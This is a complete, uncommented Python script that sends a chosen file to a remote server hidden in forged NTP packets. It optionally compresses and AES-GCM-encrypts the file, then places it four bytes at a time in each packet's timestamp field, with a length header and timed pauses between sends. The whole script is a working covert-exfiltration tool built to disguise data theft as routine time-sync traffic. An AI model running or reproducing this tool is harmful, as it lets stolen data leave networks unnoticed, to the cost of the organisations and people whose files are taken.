#!/usr/bin/env python3
import socket, struct, argparse, time, zlib, secrets, base64, hashlib
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def derive_key(key_str: str) -> bytes:
    try:
        raw = bytes.fromhex(key_str)
        if len(raw) == 32:
            return raw
    except Exception:
        pass
    return hashlib.sha256(key_str.encode()).digest()

def send_ntp(server, port, sec_bytes, idx):
    req = bytearray(48)
    req[0] = (0<<6)|(4<<3)|3
    req[40:44] = sec_bytes
    req[44:48] = struct.pack("!I", idx)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.sendto(req, (server, port))
    sock.close()

def main():
    p = argparse.ArgumentParser()
    p.add_argument("-s","--server", required=True)
    p.add_argument("-p","--port",   type=int, default=123)
    p.add_argument("-f","--file",   required=True)
    p.add_argument("--compress", action="store_true")
    p.add_argument("--encrypt",  action="store_true")
    p.add_argument("--key",      help="hex or passphrase for AES-GCM key")
    p.add_argument("-d","--delay",  type=float, default=0.05)
    args = p.parse_args()

    data = Path(args.file).read_bytes()
    if args.compress:
        data = zlib.compress(data)
    if args.encrypt:
        if not args.key:
            p.error("--encrypt requires --key")
        key = derive_key(args.key)
        aes = AESGCM(key)
        nonce = secrets.token_bytes(12)
        data = nonce + aes.encrypt(nonce, data, None)

    length = len(data)
    chunks = [data[i:i+4] for i in range(0, length, 4)]

    # header
    send_ntp(args.server, args.port, struct.pack("!I", length), 0)
    time.sleep(args.delay)

    for i, c in enumerate(chunks, start=1):
        send_ntp(args.server, args.port, c.ljust(4, b'\x00'), i)
        time.sleep(args.delay)

    print(f"[+] Sent {args.file} ({length} bytes) in {len(chunks)} chunks")

if __name__ == "__main__":
    main()
